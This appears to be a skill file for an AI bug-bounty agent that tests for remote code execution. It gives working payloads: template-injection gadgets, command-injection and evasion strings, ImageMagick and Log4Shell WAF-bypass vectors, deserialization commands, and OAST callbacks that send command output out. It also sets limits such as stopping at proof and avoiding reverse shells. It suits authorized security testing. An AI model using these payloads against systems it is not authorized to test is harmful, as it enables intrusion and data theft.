---
name: rce
description: RCE testing covering command injection, deserialization, template injection, and code evaluation
---

# RCE

Remote code execution leads to full server control when input reaches code execution primitives: OS command wrappers, dynamic evaluators, template engines, deserializers, media pipelines, and build/runtime tooling. Focus on quiet, portable oracles and chain to stable shells only when needed.

## Attack Surface

**Command Execution**
- OS command execution via wrappers (shells, system utilities, CLIs)

**Dynamic Evaluation**
- Template engines, expression languages, eval/vm

**Deserialization**
- Insecure deserialization and gadget chains across languages

**Media Pipelines**
- ImageMagick, Ghostscript, ExifTool, LaTeX, ffmpeg

**SSRF Chains**
- Internal services exposing execution primitives (FastCGI, Redis)

**Container Escalation**
- App RCE to node/cluster compromise via Docker/Kubernetes

## Detection Channels

### Time-Based

**Unix**
- `;sleep 1`, `` `sleep 1` ``, `|| sleep 1`
- Gate delays with short subcommands to reduce noise

**Windows**
- CMD: `& timeout /t 2 &`, `ping -n 2 127.0.0.1`
- PowerShell: `Start-Sleep -s 2`

### OAST

Use `interactsh-client -v` in the sandbox to mint a unique callback
domain (`*.oast.fun`); substitute it for `attacker.tld` below. Each
invocation prints inbound DNS/HTTP hits to stdout in real time.

**DNS**
```bash
nslookup $(whoami).xyz.oast.fun
```

**HTTP**
```bash
curl https://xyz.oast.fun/$(hostname)
```

### Output-Based

**Direct**
```bash
;id;uname -a;whoami
```

**Encoded**
```bash
;(id;hostname)|base64
```

## Key Vulnerabilities

### Command Injection

**Delimiters and Operators**
- Unix: `; | || & && `cmd` $(cmd) $() ${IFS}` newline/tab
- Windows: `& | || ^`

**Argument Injection**
- Inject flags/filenames into CLI arguments (e.g., `--output=/tmp/x`, `--config=`)
- Break out of quoted segments by alternating quotes and escapes
- Environment expansion: `$PATH`, `${HOME}`, command substitution
- Windows: `%TEMP%`, `!VAR!`, PowerShell `$(...)`
- When a shell-free subprocess (`execve`/`subprocess.run([...])`) receives a user-controlled argument, load `argument_injection` to test option smuggling and any separately identified argv or secondary-parser boundary.

**Path and Builtin Confusion**
- Force absolute paths (`/usr/bin/id`) vs relying on PATH
- Use builtins or alternative tools (`printf`, `getent`) when `id` is filtered
- Use `sh -c` or `cmd /c` wrappers to reach the shell

**Evasion**
- Whitespace/IFS: `${IFS}`, `$'\t'`, `<`
- Token splitting: `w'h'o'a'm'i`, `w"h"o"a"m"i`
- Variable building: `a=i;b=d; $a$b`
- Base64 stagers: `echo payload | base64 -d | sh`
- PowerShell: `IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))`

### Template Injection

Identify server-side template engines: Jinja2/Twig/Blade/Freemarker/Velocity/Thymeleaf/EJS/Handlebars/Pug

**Minimal Probes** (fingerprinting and per-version gadgets: `ssti`)
```
Jinja2: {{7*7}} → {{lipsum.__globals__.os.popen('id').read()}}
Twig 2/3 (no sandbox): {{7*7}} → {{['id']|filter('system')}}
Freemarker: ${7*7} → <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```

### Deserialization and EL

**Java**
- Gadget chains via CommonsCollections/BeanUtils/Spring
- Tools: `ysoserial` (prove with `URLDNS` to an interactsh host first: no gadget needed, DNS hit = deserialization), `phpggc` for PHP (`/opt/phpggc`)
- JNDI/LDAP chains (Log4Shell-style) when lookups are reachable (`jndi_injection`)

**.NET**
- BinaryFormatter/DataContractSerializer
- APIs accepting untrusted ViewState without MAC

**PHP**
- `unserialize()` and PHAR metadata
- Autoloaded gadget chains in frameworks and plugins

**Python/Ruby**
- pickle, `yaml.load`/`unsafe_load`, Marshal
- Auto-deserialization in message queues/caches

**Expression Languages**
- OGNL/SpEL/MVEL/EL reaching Runtime/ProcessBuilder/exec

### Media and Document Pipelines

**ImageMagick/GraphicsMagick**
- policy.xml may limit delegates; still test legacy vectors
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```

**Ghostscript**
- PostScript in PDFs/PS: `%pipe%id` file operators

**ExifTool**
- Crafted metadata invoking external tools or library bugs

**LaTeX**
- `\write18`/`--shell-escape`, `\input` piping; pandoc filters

**ffmpeg**
- concat/protocol tricks mediated by compile-time flags

### SSRF to RCE

**FastCGI**
- `gopher://` to php-fpm (build FPM records to invoke system/exec)

**Redis**
- `gopher://` reaches it; proof is a harmless command's reply (`INFO server`, `PING`) — writing cron, `authorized_keys`, the webroot or loading a module changes the target and is not needed

**Admin Interfaces**
- Jenkins script console, Spark UI, Jupyter kernels reachable internally

### Container and Kubernetes — describe, do not escape

After a proven RCE, one read-only look decides how you describe the blast
radius: `ls /.dockerenv`, `cat /proc/1/cgroup`, `ls /var/run/secrets/kubernetes.io/serviceaccount/`,
`ls -l /var/run/docker.sock`. Report what exists (a service-account token,
a mounted docker socket, privileged mode) as impact. Do not read the token, call
the Kubernetes API or kubelet, touch the docker socket or `core_pattern`: those
are escapes into infrastructure the program did not ask you to compromise
(`host/sandbox_escape` §1 for the fingerprints).

## Bypass Techniques

**Encoding Differentials**
- URL encoding, Unicode normalization, comment insertion, mixed case
- Request smuggling to reach alternate parsers

**Binary Alternatives**
- Absolute paths and alternate binaries (busybox, sh, env)
- Windows variations (PowerShell vs CMD)
- Constrained language bypasses

## After execution — stop at proof

No privilege escalation, persistence, lateral movement, credential reads or
cloud-metadata calls on a bug-bounty target (`exploitation/post_exploitation`).
One harmless command proves RCE; everything beyond it adds risk and no payout.

## Testing Methodology

1. **Identify sinks** - Command wrappers, template rendering, deserialization, file converters, report generators, plugin hooks
2. **Establish oracle** - Timing, DNS/HTTP callbacks, or deterministic output diffs (length/ETag)
3. **Confirm context** - one command: `id; hostname` (Windows: `whoami & hostname`)
4. **Stop and report** - the oracle pair, the command output, the request

## False Positives

- Only crashes or timeouts without controlled behavior
- Filtered execution of a limited command subset with no attacker-controlled args
- Sandboxed interpreters executing in a restricted VM with no IO or process spawn
- Simulated outputs not derived from executed commands

## Pro Tips

1. Prefer OAST oracles; avoid long sleeps—short gated delays reduce noise
2. When command injection is weak, pivot to file write or deserialization/SSTI paths
3. Treat converters/renderers as first-class sinks; many run out-of-process with powerful delegates
4. For Java/.NET, enumerate classpaths/assemblies and known gadgets; verify with out-of-band payloads
5. Confirm environment: PATH, shell, umask, SELinux/AppArmor, container caps
6. Keep payloads portable (POSIX/BusyBox/PowerShell) and minimize dependencies
7. Document the smallest exploit chain that proves durable impact; avoid unnecessary shell drops

## Tooling

- No reverse shells: the sandbox sits behind NAT, nothing on the internet can
  connect back to it, and a shell is never needed for proof. Use output in the
  response, an interactsh DNS/HTTP callback carrying the output, or timing.
- `commix -r req.txt -p <param> --batch --level=2 --technique=t,f` for
  systematic command-injection probing (time and file-based only, no shell
  stagers); confirm its hit by hand with the marker probe below.
- `ysoserial`, `phpggc` (`/opt/phpggc`) for deserialization payloads
  (`exploitation/deserialization_gadgets`).

## Probe → signal

Prove execution with a **harmless, unique** marker, never a shell first.

| Context | Probe | Vulnerable signal |
|---|---|---|
| OS command in a parameter | `;echo BAZ$((6*7))`, `$(echo BAZ$((6*7)))`, `` `id` ``, `| id`, `%0aid` | `BAZ42` / `uid=` in the response |
| Blind | `;nslookup $(whoami).<id>.oast` / `;sleep 7` | interactsh DNS hit with the user name / 7 s delay vs 0 s control (`exploitation/blind_oob_exploitation`) |
| Argument injection (no shell) | `--output=/tmp/x`, `-oProxyCommand=`, `--exec`, git `--upload-pack=` | option interpreted (`argument_injection`) |
| Code eval (Python/JS/Ruby/PHP) | `__import__('os').popen('id').read()`, `require('child_process').execSync('id')`, `` `id` ``, `system('id')` | output reflected |
| Template engines | see `ssti` | |
| Deserialization | see `insecure_deserialization` / `exploitation/deserialization_gadgets` | |
| File upload / write | executable written to webroot | see `insecure_file_uploads` |
| Known product CVE | version-gated PoC | see `exploitation/version_1day` |

## Real-world patterns

`search_disclosed_reports(query="rce <feature>", vuln_class="rce")`:

- X/Twitter #591295 — potential pre-auth RCE on a VPN appliance ($20,160).
- GitLab #658013 — git flag injection → file overwrite → RCE ($12,000); #587854 — local file overwrite leading to command execution.
- Shopify #422944 — RCE through bulk customer update.
- Semrush #403417, Starbucks #506646 — RCE via file upload.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Importers are the top RCE surface.** Imports that turn remote API responses into objects (method/attribute injection reaching Redis or shell), archive validators that build shell commands from file names, and bulk imports — the $33k reports.
- **Argument injection into git and CLI tools.** A `ref`, branch or path parameter starting with `--` (`--output=/path`) passed to `git` or another binary.
- **Filter languages compiled to code.** JSON filter arguments passed to query libraries that support `$where`/function strings (`sift`, Mongo-style filters).
- **Markup renderers with unsafe extensions.** Wiki and document formats rendered by libraries with inline options or embedded interpreters.
- **Content-sniffing processors.** Metadata strippers and converters that pick the parser from file content, not extension (see `insecure_file_uploads`).

## Proof standard (Baz)

- One command, harmless output: `id`, `hostname`, `whoami` (Windows), or a marker computation. Capture via `evidence_steps` (`expect: "uid="`).
- Fingerprint the context (container vs host — `host/sandbox_escape` §1) before claiming "server compromise".
- Cleanup notes and the `untested` line from `exploitation/post_exploitation`.
- Blind: a DNS hit whose label carries command output (`$(whoami)`) beats a bare delay.

## Triage reality

- Rejected: "RCE" in your own sandbox/notebook feature by design, client-side code execution called RCE, self-only execution in a browser.
- Critical: any server-side command/code execution on the target's infrastructure; pre-auth raises payouts substantially.
## Tells from disclosed reports
- **Image and media pipelines:** ImageMagick/Ghostscript via PostScript renamed to `.gif` (Basecamp $5k, Semrush), ExifTool DjVu (GitLab $20k).
- **Markup engines with options:** Kramdown inline `{::options}` (GitLab $20k), wiki renderers, server-side Jinja2 or Twig (Uber $10k).
- **Query objects into libraries:** GraphQL `filter` into `sift` with `$where` (Mozilla unauthenticated RCE $12k), Elasticsearch painless via sort.
- **Argument and shell injection in helpers:** archive size validation (`gzip -dc #{path}`, $33k), git flag injection via `ref`/directory names, chat slash commands (`$(…)`).
- **Managed-service configuration:** Grafana SMTP CRLF into `rendering_args`, Kafka Connect JAAS/JNDI, Flink `jars/{id}/plan`, JDBC URL parameters.
- **Dependency confusion** (PayPal $30k, LY $11.5k, Uber $9k, Yelp pip): internal package names resolving from public registries.
- **Edge appliances with known CVEs:** Pulse VPN pre-auth file read chained to RCE ($20k), MobileIron, Exchange. Fingerprint first.
- **Exposed control planes:** Kubernetes API, Jenkins, Selenoid, JMX, Spring Actuator, debug consoles.
- **Importers that deserialize a server you control.** GitLab's GitHub importer turned attacker API responses into `Sawyer::Resource` objects whose keys overrode Ruby methods, reaching Redis command injection ($33.5k, twice). When an importer talks to "GitHub", "Jira" or "Bitbucket", point it at your own fake API and return objects with unexpected keys (`to_s`, `class`, `method`, nested hashes where strings are expected).
- **Local agents reachable from any website.** PlayStation Now ran a WebSocket server on `localhost:1235` with no origin check, so any page could drive it to run code ($15k); Ubiquiti's evostream API on `localhost:7440` launched processes as SYSTEM. For desktop apps and browser extensions in scope, list local listening ports and try them from a web page (`ws://localhost:N`, `fetch('http://127.0.0.1:N')`).
- **Proxy-path bypass to a blocked console.** Starbucks blocked `/web-console` at a local proxy, but `/josso/%5C../web-console` reached it, and jexboss then gave Java-deserialization RCE. Pair every blocked admin path with `..;/`, `%5C..`, `%2e%2e/` and a known-allowed prefix.
- **Export features that pick the filename.** A DoD report tool's "Export to Excel" took `filename=` (any extension, any folder) and `rdReportName` (the content), so it wrote a webshell. Twitter's `saveImage.php` took `filename=/../../x&extension=php`. Look for export/save endpoints whose filename or extension you can set.
- **CI and build supply chain.** An NX Cloud cache upload URL could be reused to overwrite an artifact, so the next CI build ran attacker code and leaked secrets (Mozilla fxa, $8k). Unclaimed S3 buckets still referenced in build or install scripts (`curl https://bucket.s3.amazonaws.com/x.zip | unzip`) let you ship code to whoever runs them (Mapbox, Reddit). Grep public repos for bucket names and registry URLs, then check whether they're claimable.
- **Admin settings that widen uploads.** A CMS "allowed file types" setting accepted `php` (Concrete CMS). If you have any admin-like role, check whether config pages let you allow executable extensions or change the upload directory.
- **Appliance and admin settings fields are written into config files or shell strings.** GitHub Enterprise management console (HTTP proxy, syslog, collectd, nomad SMTP, audit-log forwarding) gave root through one field each (#2325023, #2329466, #2332551, #2332623); ownCloud `files_antivirus` took an executable path/args (#903872). On any appliance or self-hosted admin panel, put a marker/`$(…)` in every text setting and look for the one that is concatenated.
- **Generated-config injection.** Kubernetes ingress-nginx pasted Ingress `path` and annotations (`permanent-redirect`, `connection-proxy-header`) straight into `nginx.conf`; `log_format` + `access_log` then wrote a file that could be included (K8s #1620702, #1728174 $2.5k). A newline or `;}` in any value that lands in nginx/syslog-ng/Apache config is a candidate.
- **Escaping applied to values but not to keys.** Taskcluster `shell.escape` covered env values and commands but not the env var NAME, giving host command execution (Mozilla #2221404). Try the injection in header names, JSON keys, env names and label keys, not only values.
- **Second-order via import/restore that skips signup validation.** Discourse validated usernames on signup, but an admin backup restore let the DB carry `x;wget host`, executed later in a backtick'd gzip export (#214022). Where input is validated at one entry point, look for a second route (import, restore, sync, API) that writes the same field.
- **Undocumented or extra fields reach the sink.** Indy POOL_UPGRADE took an unlisted `package` field into `dpkg -s <pkg>` (#1705717); Revive Adserver's `logical` limitation fix was bypassed with `type`, an extra `component` param, and XML-RPC `ox.setChannelTargeting` (#3781492, #3744200, #3656781). Add parameters the form does not send, and after a fix retest every alternate API for the same data.
- **Values from a server you control become input.** AirOS ran a redirect URL and a `Set-Cookie` value from the attacker's remote server through a shell (#139398, #128750). Anything the target fetches from a URL you set (update checks, speed tests, feeds) can carry the payload in its response.
- **Diagnostic and speed-test CGIs.** `sptest_action.cgi?target=1.2.3.4;touch /tmp/x;` (Ubiquiti #119317), ntpasswd.php (#269066), a legacy `gMapBuild.py` where `cumTime=${{"sleep","13"})}$` delayed the reply (DoD #954398). Ping/traceroute/target fields on embedded devices and old `cgi-bin/*.py|pl|php` are first tries, often reachable by a read-only user.
- **Ruby opens `|cmd` filenames.** `Kernel#open`, `File.read`-alikes via `Pathname("|touch x").read`, `Net::FTP#gettextfile` (default localfile = remote basename), `OptionParser#load("|cmd")`, `Rake::FileList`, `un.rb` all execute a name that starts with `|` (#651518, #449482, #294462, #1090678, #1158824). In Ruby apps, a user-controlled filename/path passed to `open` is RCE.
- **Wrappers that build shell lines from file or package names.** Nextcloud Extract `exec("unrar x \"$file\"")` with quotes in the archive name (#546753); aws-cdk `echo '${data}'` broken out through a package.json dependency version (#3637898); WebPageTest `filter=$(\`wget host/$(id)\`)` (found by reading the open-source app, Shopify #73567). When source is public, grep `exec(`/`system(`/backticks for variables that come from request or archive content.
- **PHP quirks.** Valve partner site took a PHP callback NAME in a parameter; swapping to `array_diff_uassoc` reached `assert()` (#518348); Nextcloud user_ldap `$action($loginName)` variable function (#145343); `vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php` evaluates the POST body (Nextcloud #820146); Juniper J-Web `?PHPRC=/dev/fd/0` with POST `auto_prepend_file="/etc/passwd"` (CVE-2023-36845, #2182202); CVE-2019-11043 on nginx+php-fpm (#720306). Check vendor dirs and `php.ini`-style overrides.
- **Code eval hidden in "filter" or "layout" features.** IPS `block_content=…%0A}}phpinfo();die;/*` landed in an eval'd theme template (#1092574); Revive delivery limitations compiled to PHP and eval'd at serve time; ES painless via GraphQL `sort_query` proven by ordering differential rather than a command (#3694007 $7k); Solr `VelocityResponseWriter` and DataImportHandler (DoD #822002, #962013); Rails `render params[:id]` inline template (#113928); Rails web-console reachable via spoofed client-IP header (#44513).
- **Libraries that compile schemas or templates to code.** fastify serialization schema property names, `is-my-json-valid`, `ajv` with attacker schema, lodash/dot `_.template` and amplify-velocity-template without prototype guards reached `new Function` (#532667, #897974, #904672, #390929, #3897236). In Node apps, any user-supplied JSON schema/template is a code-exec candidate; prototype pollution makes `dot`/lodash exploitable.
- **Node prototype pollution reaches child processes.** `Object.prototype.NODE_OPTIONS = '--require=…'` or `--experimental-loader="data:text/javascript,…"` runs code in any later `spawn` of node (#878181). When pollution is found, look for a spawn sink before reporting it only as pollution.
- **File upload filter tricks that paid.** Trailing space `shell.asp ` (Starbucks #506646), `poc.asp%00.jpg` null byte (DoD #2054184), `.php5` (ownCloud #84374), exiftool `-documentname='<?php…?>'` in a PNG renamed `.php` where the 500 error still saved the file under `uploads/profile/<user><timestamp>.php` (#357858), avatar-from-URL keeping the remote extension (ExpressionEngine #149268), Concrete CMS log-path extension check (#841947). Check the saved path even when the response is an error.
- **Package and archive imports extract into the webroot.** SCORM/e-learning zips (DoD #1122791), `.prpt` reports with beanshell (Pentaho, #1677047), channel-set and theme imports with predictable temp folder names (ExpressionEngine #335761, Concrete5 uniqid() folder brute-forced in 5 hex chars #1350444). Browse for the extraction path or guess it.
- **Path traversal on package registries and file APIs.** GitLab Maven upload with `%2e%2e%2f` and `curl --path-as-is` PUT overwrote `authorized_keys` ($12k, #733072); GitLab import skipped `..` names with a regex that missed symlinks, so delete-and-reimport wrote files (#378148); Imgur `imageid=../../../../etc/passwd` on the editor (#122475); Nextcloud `copyFromStorage` skipped the blacklist and moved `.htaccess` in (#228825); Aviatrix `account_name=/../../x.php&data=<?php…` (#1356845).
- **Config-file writes become code.** Burp user.vmoptions `-XX:OnOutOfMemoryError=cmd` (#1274695), RDoc `.rdoc_options` YAML (#2438265), GitLab Runner Windows `DOCKER_AUTH_CONFIG` `credHelpers` (#955016), Amazon Q CLI auto-loading repo `.amazonq/mcp.json` (#3427370). A file-write primitive is RCE if you can name a config the target later loads.
- **CI template interpolation.** `${{ github.event.pull_request.title }}` inside `run:` (Hyperledger #2471956); `pull_request_target` checking out the fork then `npm ci` (DDG #3619288); Airflow templated `bash_command` taking `run_id`, dataset URIs or connection extras (#1776476, #2705661, #1891795). Grep workflows and DAGs for untrusted event fields inside shell steps.
- **Log4Shell proof and WAF bypass.** Triagers closed Krisp (#1431624) because the canary only saw a plain resolve; the proof is a lookup-expanded label like `${jndi:ldap://${hostName}.x.oast/a}` coming back with the hostname (DoD #1624137). Nested lookups beat WAFs: `${j${main:\k5:-Nd}i${spring:k5:-:}ldap://${sys:user.name}-id.oast/}` (Acronis #1430622). Put it in query params, UA, search boxes.
- **Java and .NET 1-day fingerprints that kept paying on DoD/telecom.** WebLogic wls-wsat XMLDecoder (CVE-2017-10352/3506; timing-only proof `<object class="java.lang.Thread" method="sleep"><long>12000</long>`), JBoss `/invoker/JMXInvokerServlet` and EJBInvokerServlet, JBossMQ, Struts S2-045 Content-Type OGNL, Confluence OGNL CVE-2021-26084, Primefaces `pfdrt` EL (DNS proof when outbound HTTP is blocked), Liferay `/api/jsonws/invoke` (CVE-2020-7961), Atlassian Crowd pdkinstall, Solr/log4j, VMware Workspace ONE freemarker SSTI (CVE-2022-22954), ForgeRock OpenAM Jato `Click1` gadget, DNN `DNNPersonalization` cookie, SharePoint picker.aspx, PAN-OS GlobalProtect `SESSID` traversal, F5 TMUI, Ivanti CSA, Cisco Smart Install port 4786, Jenkins `/script` and `/_script`. Fingerprint, run the public PoC with a DNS/sleep payload, stop.
- **Default and first-run credentials gave RCE through the product's own features.** Portainer first-run create-admin → Docker containers (Nextcloud #1332433), Pentaho `admin/password`, WordPress OneLogin `@@@nopass@@@` over XML-RPC (Uber #138869), exposed Java debug consoles (MTN #767482), Rails/Rocket secret_token or static `secret_key_base` leaked in public GitHub → signed Marshal cookie (GHE #206227, Algolia #134321).
- **.NET ViewState and Rails Marshal cookies.** `ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "ping x.oast" -o raw | base64 -d | gzip | base64 -w0` for `__VSTATE` without MAC (8x8 #1391576); Rails MessageVerifier with a known secret (#473888). Ping/DNS command is the safe proof.
- **Electron and desktop clients.** HTML/XSS injection becomes RCE through `shell.openExternal`, `nodeIntegration`, or custom protocols: Slack `slack://` handler `a=');eval(atob('…'));String('` (#79348), Slack HTML notifications + `_top` redirect (#783877), Rocket.Chat `window.open(…,'nodeIntegration=true,preload=\\\\host\\x.js')` and the RegExp.prototype.test override (#943725, #899964), Basecamp unanchored internal-domain regex (`launchpad.dev.attacker.com`, #1016966), Simplenote XSS on print (#358049), macOS `.terminal` files without quarantine (#470637). XSS in a desktop app deserves an RCE attempt, not a medium.
- **Windows-specific.** Notepad++ `cmd /K cd "$(DIR)"` defeated by `%VAR%` expansion in folder names (#494979); Node BatBadBut: `spawn` of `.bat/.cmd` without a shell still injects through args (#2461831); Jitsi URL scheme (#1692603); DLL hijack via missing `Wtsapi32.dll.dll` (low unless the install dir is writable).
- **Media pipelines, concrete forms.** ImageMagick MVG saved as `x.gif`: `image over 0,0 0,0 'https://127.0.0.1/x.php?x=\`wget -O- host\`'` (HackerOne #135072); ffmpeg HLS playlist upload reading local files in thumbnailing (Flickr #487008, TikTok #1024575, Imgur vidgif #115978); Active Storage variant transformations passed to mini_magick (CVE-2022-21831, #1652042, #1154034); espeak text-to-speech with `` `whoami` `` (8x8 #807961).
- **SQLi to command execution.** User-Agent time-based SQLi → `xp_cmdshell` → DNS exfil of output (Sony #1339430). Upgrade stacked-query MSSQL injection by DNS-carried `whoami`, not a shell.
- **SSI and log poisoning.** `<!--#exec cmd="id"-->` in a form field (DoD #192931); public `wp-content/debug.log` plus User-Agent poisoning as an LFI-to-code path (Udemy #60058).
- **XSS in an admin session to code.** WordPress editor-role XSS framed `plugin-editor.php` same-origin, rewrote a plugin and redirected to it (#263718); GHE-style admin consoles are the same. A stored XSS that reaches an admin with a file editor, plugin upload or theme editor is an RCE chain, state the chain.
- **php-fpm CVE-2019-11043 signal.** On nginx with `fastcgi_split_pathinfo` and no `try_files`, `/index.php/PHP%0Ais_the_shittiest_lang.php?` plus a long query makes `PATH_INFO` underflow: a 502 or responses that vary between requests are the tell (public tool phuip-fpizdam, #720306). Confirm with a harmless command only.
- **Python `str.format` injection leaks config.** Airflow built a log URL with `.format()` on a user-supplied `run_id`, so `{ti.task.__class__.__init__.__globals__[conf].__dict__}` printed config and secrets, triggered through `get_logs_with_metadata?try_number=9999` (CVE-2022-40604, IBB $8000). In Python apps, send `{0.__class__}` and `{x.__init__.__globals__}` into any value that later lands in a log line, URL or message template.
- **Image resizers can leak memory.** An ImageMagick GIF with an uninitialised palette was uploaded as a listing photo; the resized preview downloaded back contained leaked heap bytes in its pixels (Avito #271355). On upload-and-resize features, diff the output pixels of odd GIFs; this is an info leak, so report it as one.
- **Embedded interpreters and regex engines that run user input pay on memory bugs.** Shopify Scripts' sandboxed mruby paid $8-10k per bug (e.g. #187305); Oniguruma heap corruption via `mb_ereg` or Ruby regexes built from user input (CVE-2017-9224..9229); a crafted Ruby `Regexp` source double free (CVE-2022-28738, $4000). A crash alone is not RCE, so call it a crash or leak unless you control the corruption.
- **PHP native parsers reached through uploads.** GD (`imagescale` UAF, `imagecropauto`, `gdImageWebp` int overflow, GIF infinite loop CVE-2018-5711), `exif_thumbnail` overflow, `exif_read_data` TIFF crashes and phar `__HALT_COMPILER` overreads paid $500-1500 through the Internet Bug Bounty. Fingerprint the PHP and GD version first, then treat a hit as a crash or leak unless a public exploit applies.
- **nginx `mp4` module overread.** Videos served through `ngx_http_mp4_module` (`file.mp4?start=<seconds>` pseudo-streaming works) were affected by CVE-2024-7347 ($2142). It is a read or crash bug, not code execution, so report it as such.
- **Low-value or rejected.** Library-level command concatenation in unused npm modules (≈40 reports, $0), `curl`/Ruby self-supplied CLI arguments, scanner-style CSV formula injection (`=cmd|' /C calc'!A0`; payload variants `;=cmd|…`, leading `%0A-3+3+cmd|…`, `,=2+2-2+3+cmd|…` bypass escapers but stay low), escape-sequence injection, CORS-only reports filed as RCE, Log4Shell with only a DNS resolve.
